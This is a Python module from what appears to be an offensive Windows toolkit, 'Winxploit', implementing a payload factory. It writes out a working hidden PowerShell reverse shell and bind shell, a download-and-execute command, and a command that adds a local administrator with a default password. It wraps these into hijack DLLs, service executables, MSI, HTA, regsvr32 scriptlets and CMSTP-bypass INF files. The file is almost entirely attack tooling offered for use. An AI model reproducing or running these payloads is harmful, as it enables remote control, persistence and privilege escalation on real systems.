"""
winxploit.payload.factory - Payload Generation Factory
=======================================================

Generates DLLs, executables, scripts, and shellcode wrappers for
use with Winxploit exploitation modules.

The factory provides a unified interface for producing payloads in
multiple formats (PE DLLs, EXEs, PowerShell, batch, VBScript, HTA,
COM scriptlets, INF files, MSI packages, and C# source) from a small
set of payload *types* (reverse shell, bind shell, command execution,
user creation, download-and-execute).

Usage::

    from winxploit.payload.factory import PayloadFactory, PayloadType, PayloadFormat

    factory = PayloadFactory()

    # Generate a PowerShell reverse shell
    result = factory.generate(
        PayloadType.REVERSE_SHELL,
        PayloadFormat.PS1,
        host="10.0.0.1",
        port=4444,
    )
    result.save(Path("payload.ps1"))

    # Generate a DLL that runs a command
    dll = factory.generate_dll("net user hacker P@ss123 /add")
    dll.save(Path("payload.dll"))

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import base64
import hashlib
import logging
import struct
import tempfile
from dataclasses import dataclass, field
from enum import Enum
from pathlib import Path
from typing import Any

from winxploit.payload.encoder import base64_encode_ps, xor_encode
from winxploit.payload.templates.dll_template import (
    compile_dll,
    generate_dll_source,
    generate_dll_x64,
    generate_dll_x86,
)
from winxploit.payload.templates.script_templates import (
    generate_bat_payload,
    generate_csharp_payload,
    generate_hta_payload,
    generate_inf_payload,
    generate_msi_payload,
    generate_powershell_download_exec,
    generate_powershell_reverse_shell,
    generate_sct_payload,
    generate_vbs_payload,
)
from winxploit.payload.templates.service_exe import (
    compile_service_exe,
    generate_service_source,
)

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Enums
# ---------------------------------------------------------------------------


class PayloadType(Enum):
    """Defines the *action* the payload performs on the target."""

    REVERSE_SHELL = "reverse_shell"
    """TCP reverse shell connecting back to attacker."""

    BIND_SHELL = "bind_shell"
    """TCP bind shell listening on a port."""

    COMMAND_EXEC = "command_exec"
    """Execute a single command."""

    ADD_USER = "add_user"
    """Add a local administrator user."""

    DOWNLOAD_EXEC = "download_exec"
    """Download a file from a URL and execute it."""


class PayloadFormat(Enum):
    """Defines the *file format* of the generated payload."""

    DLL_X64 = "dll_x64"
    """64-bit Windows DLL."""

    DLL_X86 = "dll_x86"
    """32-bit Windows DLL."""

    EXE_X64 = "exe_x64"
    """64-bit Windows executable."""

    EXE_X86 = "exe_x86"
    """32-bit Windows executable."""

    MSI = "msi"
    """Windows Installer package (WiX XML source)."""

    PS1 = "ps1"
    """PowerShell script."""

    BAT = "bat"
    """Windows batch script."""

    VBS = "vbs"
    """VBScript."""

    HTA = "hta"
    """HTML Application."""

    SCT = "sct"
    """COM scriptlet for ``regsvr32``."""

    INF = "inf"
    """INF file for ``CMSTP`` bypass."""

    CS_SOURCE = "cs_source"
    """C# source code for on-target compilation."""


# ---------------------------------------------------------------------------
# File extension mapping
# ---------------------------------------------------------------------------

_FORMAT_EXTENSIONS: dict[PayloadFormat, str] = {
    PayloadFormat.DLL_X64: ".dll",
    PayloadFormat.DLL_X86: ".dll",
    PayloadFormat.EXE_X64: ".exe",
    PayloadFormat.EXE_X86: ".exe",
    PayloadFormat.MSI: ".wxs",
    PayloadFormat.PS1: ".ps1",
    PayloadFormat.BAT: ".bat",
    PayloadFormat.VBS: ".vbs",
    PayloadFormat.HTA: ".hta",
    PayloadFormat.SCT: ".sct",
    PayloadFormat.INF: ".inf",
    PayloadFormat.CS_SOURCE: ".cs",
}

_FORMAT_FILENAMES: dict[PayloadFormat, str] = {
    PayloadFormat.DLL_X64: "payload.dll",
    PayloadFormat.DLL_X86: "payload.dll",
    PayloadFormat.EXE_X64: "payload.exe",
    PayloadFormat.EXE_X86: "payload.exe",
    PayloadFormat.MSI: "payload.wxs",
    PayloadFormat.PS1: "payload.ps1",
    PayloadFormat.BAT: "payload.bat",
    PayloadFormat.VBS: "payload.vbs",
    PayloadFormat.HTA: "payload.hta",
    PayloadFormat.SCT: "payload.sct",
    PayloadFormat.INF: "payload.inf",
    PayloadFormat.CS_SOURCE: "payload.cs",
}


# ---------------------------------------------------------------------------
# GeneratedPayload
# ---------------------------------------------------------------------------


@dataclass(slots=True)
class GeneratedPayload:
    """Encapsulates a generated payload with metadata.

    Attributes:
        data:     Raw payload bytes.
        format:   The payload format that was generated.
        filename: Suggested filename for saving.
        size:     Size of *data* in bytes.
        sha256:   SHA-256 hex digest of *data* for tracking.
        metadata: Additional metadata (command, host, port, etc.).
    """

    data: bytes
    format: PayloadFormat
    filename: str
    size: int
    sha256: str
    metadata: dict[str, Any] = field(default_factory=dict)

    def save(self, path: Path) -> Path:
        """Write the payload to disk.

        Args:
            path: Destination file path.  Parent directories are
                  created automatically if they do not exist.

        Returns:
            The resolved *path* after writing.
        """
        path = path.resolve()
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(self.data)
        logger.info(
            "Payload saved: %s (%d bytes, SHA-256: %s)",
            path,
            self.size,
            self.sha256[:16] + "...",
        )
        return path

    def to_base64(self) -> str:
        """Return the payload data encoded as a base64 string.

        Returns:
            Base64-encoded representation of *data*.
        """
        return base64.b64encode(self.data).decode("ascii")

    def __repr__(self) -> str:
        return (
            f"<GeneratedPayload format={self.format.value!r} "
            f"size={self.size} sha256={self.sha256[:16]}...>"
        )


# ---------------------------------------------------------------------------
# Helper: create GeneratedPayload from data
# ---------------------------------------------------------------------------


def _make_payload(
    data: bytes,
    fmt: PayloadFormat,
    filename: str | None = None,
    metadata: dict[str, Any] | None = None,
) -> GeneratedPayload:
    """Construct a :class:`GeneratedPayload` from raw bytes."""
    return GeneratedPayload(
        data=data,
        format=fmt,
        filename=filename or _FORMAT_FILENAMES.get(fmt, "payload.bin"),
        size=len(data),
        sha256=hashlib.sha256(data).hexdigest(),
        metadata=metadata or {},
    )


# ---------------------------------------------------------------------------
# Command builders for payload types
# ---------------------------------------------------------------------------


def _build_command(
    payload_type: PayloadType,
    **kwargs: Any,
) -> str:
    """Build a Windows command string for the given payload type.

    Args:
        payload_type: The type of payload action.
        **kwargs:     Parameters specific to each payload type.

    Returns:
        A command string suitable for ``cmd /c``.

    Raises:
        ValueError: If required parameters are missing.
    """
    match payload_type:
        case PayloadType.REVERSE_SHELL:
            host = kwargs.get("host")
            port = kwargs.get("port")
            if not host or not port:
                raise ValueError(
                    "REVERSE_SHELL requires 'host' and 'port' parameters"
                )
            # PowerShell reverse shell (inline)
            return (
                f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command "
                f"\"$c=New-Object Net.Sockets.TCPClient('{host}',{port});"
                f"$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};"
                f"while(($i=$s.Read($b,0,$b.Length))-ne 0)"
                f"{{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
                f"$o=(iex $d 2>&1|Out-String);"
                f"$r=$o+'PS '+(pwd).Path+'> ';"
                f"$sb=([Text.Encoding]::ASCII).GetBytes($r);"
                f"$s.Write($sb,0,$sb.Length);$s.Flush()}};$c.Close()\""
            )

        case PayloadType.BIND_SHELL:
            port = kwargs.get("port", 4444)
            return (
                f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command "
                f"\"$l=New-Object Net.Sockets.TcpListener([Net.IPAddress]::Any,{port});"
                f"$l.Start();$c=$l.AcceptTcpClient();$s=$c.GetStream();"
                f"[byte[]]$b=0..65535|%{{0}};"
                f"while(($i=$s.Read($b,0,$b.Length))-ne 0)"
                f"{{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
                f"$o=(iex $d 2>&1|Out-String);"
                f"$r=$o+'PS '+(pwd).Path+'> ';"
                f"$sb=([Text.Encoding]::ASCII).GetBytes($r);"
                f"$s.Write($sb,0,$sb.Length);$s.Flush()}};"
                f"$c.Close();$l.Stop()\""
            )

        case PayloadType.COMMAND_EXEC:
            command = kwargs.get("command")
            if not command:
                raise ValueError(
                    "COMMAND_EXEC requires a 'command' parameter"
                )
            return command

        case PayloadType.ADD_USER:
            username = kwargs.get("username", "winxploit")
            password = kwargs.get("password", "Winxpl0it!2026")
            return (
                f"net user {username} {password} /add && "
                f"net localgroup administrators {username} /add"
            )

        case PayloadType.DOWNLOAD_EXEC:
            url = kwargs.get("url")
            if not url:
                raise ValueError(
                    "DOWNLOAD_EXEC requires a 'url' parameter"
                )
            output_name = kwargs.get("output_name", "update.exe")
            return (
                f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command "
                f"\"(New-Object Net.WebClient).DownloadFile('{url}',"
                f"'$env:TEMP\\{output_name}');"
                f"Start-Process '$env:TEMP\\{output_name}'\""
            )

        case _:
            raise ValueError(f"Unknown payload type: {payload_type}")


# ---------------------------------------------------------------------------
# PayloadFactory
# ---------------------------------------------------------------------------


class PayloadFactory:
    """Central factory for generating payloads in various formats.

    The factory maps (:class:`PayloadType`, :class:`PayloadFormat`) pairs
    to the appropriate template generator.  It also provides convenience
    methods for common scenarios (DLL hijack, MSI abuse, service binary).

    Example::

        factory = PayloadFactory()
        payload = factory.generate(
            PayloadType.COMMAND_EXEC,
            PayloadFormat.DLL_X64,
            command="whoami > C:\\\\out.txt",
        )
        payload.save(Path("/tmp/payload.dll"))
    """

    def __init__(self) -> None:
        self._logger = logging.getLogger(f"{__name__}.PayloadFactory")

    # -- Primary entry point -------------------------------------------------

    def generate(
        self,
        payload_type: PayloadType,
        fmt: PayloadFormat,
        **kwargs: Any,
    ) -> GeneratedPayload:
        """Generate a payload of the given type in the specified format.

        Args:
            payload_type: The action the payload should perform.
            fmt:          The output file format.
            **kwargs:     Parameters for the payload (host, port, command,
                          username, password, url, etc.).

        Returns:
            A :class:`GeneratedPayload` containing the raw bytes and
            metadata.

        Raises:
            ValueError: If the type/format combination is unsupported
                or required parameters are missing.
        """
        self._logger.info(
            "Generating %s payload in %s format",
            payload_type.value,
            fmt.value,
        )

        # Script formats that need special handling for reverse shells
        if (
            payload_type == PayloadType.REVERSE_SHELL
            and fmt == PayloadFormat.PS1
        ):
            host = kwargs.get("host")
            port = kwargs.get("port")
            if not host or not port:
                raise ValueError(
                    "REVERSE_SHELL requires 'host' and 'port' parameters"
                )
            script = generate_powershell_reverse_shell(host, int(port))
            return _make_payload(
                script.encode("utf-8"),
                fmt,
                metadata={"host": host, "port": port},
            )

        # Download-exec has a dedicated PS template
        if (
            payload_type == PayloadType.DOWNLOAD_EXEC
            and fmt == PayloadFormat.PS1
        ):
            url = kwargs.get("url")
            if not url:
                raise ValueError(
                    "DOWNLOAD_EXEC requires a 'url' parameter"
                )
            script = generate_powershell_download_exec(url)
            return _make_payload(
                script.encode("utf-8"),
                fmt,
                metadata={"url": url},
            )

        # For all other combinations, build the command and dispatch
        command = _build_command(payload_type, **kwargs)
        return self._generate_for_format(command, fmt, kwargs)

    # -- Format dispatch -----------------------------------------------------

    def _generate_for_format(
        self,
        command: str,
        fmt: PayloadFormat,
        kwargs: dict[str, Any],
    ) -> GeneratedPayload:
        """Dispatch to the correct template based on *fmt*."""
        metadata = {"command": command, **kwargs}

        match fmt:
            case PayloadFormat.DLL_X64:
                data = generate_dll_x64(command)
                return _make_payload(data, fmt, metadata=metadata)

            case PayloadFormat.DLL_X86:
                data = generate_dll_x86(command)
                return _make_payload(data, fmt, metadata=metadata)

            case PayloadFormat.EXE_X64:
                return self._generate_exe(command, arch="x64", metadata=metadata)

            case PayloadFormat.EXE_X86:
                return self._generate_exe(command, arch="x86", metadata=metadata)

            case PayloadFormat.PS1:
                # Generic PS1 -- wrap command in EncodedCommand
                encoded = base64_encode_ps(command)
                script = (
                    f"powershell -NoP -NonI -W Hidden "
                    f"-EncodedCommand {encoded}"
                )
                return _make_payload(
                    script.encode("utf-8"), fmt, metadata=metadata
                )

            case PayloadFormat.BAT:
                script = generate_bat_payload(command)
                return _make_payload(
                    script.encode("utf-8"), fmt, metadata=metadata
                )

            case PayloadFormat.VBS:
                script = generate_vbs_payload(command)
                return _make_payload(
                    script.encode("utf-8"), fmt, metadata=metadata
                )

            case PayloadFormat.HTA:
                script = generate_hta_payload(command)
                return _make_payload(
                    script.encode("utf-8"), fmt, metadata=metadata
                )

            case PayloadFormat.SCT:
                script = generate_sct_payload(command)
                return _make_payload(
                    script.encode("utf-8"), fmt, metadata=metadata
                )

            case PayloadFormat.INF:
                script = generate_inf_payload(command)
                return _make_payload(
                    script.encode("utf-8"), fmt, metadata=metadata
                )

            case PayloadFormat.MSI:
                script = generate_msi_payload(command)
                return _make_payload(
                    script.encode("utf-8"), fmt, metadata=metadata
                )

            case PayloadFormat.CS_SOURCE:
                source = generate_csharp_payload(command)
                return _make_payload(
                    source.encode("utf-8"), fmt, metadata=metadata
                )

            case _:
                raise ValueError(f"Unsupported format: {fmt}")

    def _generate_exe(
        self,
        command: str,
        arch: str,
        metadata: dict[str, Any],
    ) -> GeneratedPayload:
        """Generate a service EXE (source or compiled).

        Attempts compilation with MinGW; falls back to C source output
        if the cross-compiler is not available.
        """
        source = generate_service_source(command)
        fmt = PayloadFormat.EXE_X64 if arch == "x64" else PayloadFormat.EXE_X86

        # Attempt compilation
        with tempfile.NamedTemporaryFile(suffix=".exe", delete=False) as tmp:
            tmp_path = Path(tmp.name)

        compiled = compile_service_exe(source, tmp_path, arch=arch)
        if compiled is not None and compiled.exists():
            data = compiled.read_bytes()
            compiled.unlink(missing_ok=True)
            return _make_payload(data, fmt, metadata=metadata)

        # Fallback: return C source
        self._logger.warning(
            "MinGW not available; returning C source instead of compiled EXE"
        )
        tmp_path.unlink(missing_ok=True)
        return _make_payload(
            source.encode("utf-8"),
            fmt,
            filename=f"service_payload.c",
            metadata={**metadata, "note": "C source (compile with MinGW)"},
        )

    # -- Convenience methods -------------------------------------------------

    def generate_dll(
        self,
        command: str,
        arch: str = "x64",
    ) -> GeneratedPayload:
        """Generate a DLL that executes *command* on load.

        This is a convenience wrapper for DLL hijack and side-loading
        payloads.

        Args:
            command: The command to execute.
            arch:    Target architecture (``"x64"`` or ``"x86"``).

        Returns:
            A :class:`GeneratedPayload` containing the DLL.
        """
        fmt = PayloadFormat.DLL_X64 if arch == "x64" else PayloadFormat.DLL_X86
        return self.generate(
            PayloadType.COMMAND_EXEC, fmt, command=command
        )

    def generate_msi(self, command: str) -> GeneratedPayload:
        """Generate an MSI payload (WiX XML source).

        Convenience wrapper for ``msiexec`` abuse scenarios.

        Args:
            command: The command to execute during MSI installation.

        Returns:
            A :class:`GeneratedPayload` containing the WiX XML source.
        """
        return self.generate(
            PayloadType.COMMAND_EXEC, PayloadFormat.MSI, command=command
        )

    def generate_service_exe(
        self,
        command: str,
        arch: str = "x64",
    ) -> GeneratedPayload:
        """Generate a service binary that executes *command*.

        Used for Windows service abuse escalation techniques
        (unquoted service paths, weak service permissions, etc.).

        Args:
            command: The command to execute when the service starts.
            arch:    Target architecture (``"x64"`` or ``"x86"``).

        Returns:
            A :class:`GeneratedPayload` containing the compiled EXE
            or C source if MinGW is not available.
        """
        fmt = PayloadFormat.EXE_X64 if arch == "x64" else PayloadFormat.EXE_X86
        return self.generate(
            PayloadType.COMMAND_EXEC, fmt, command=command
        )

    # -- Listing / introspection ---------------------------------------------

    @staticmethod
    def list_payload_types() -> list[PayloadType]:
        """Return all supported payload types."""
        return list(PayloadType)

    @staticmethod
    def list_formats() -> list[PayloadFormat]:
        """Return all supported payload formats."""
        return list(PayloadFormat)

    @staticmethod
    def get_extension(fmt: PayloadFormat) -> str:
        """Return the file extension for a given format.

        Args:
            fmt: The payload format.

        Returns:
            The file extension including the leading dot.
        """
        return _FORMAT_EXTENSIONS.get(fmt, ".bin")
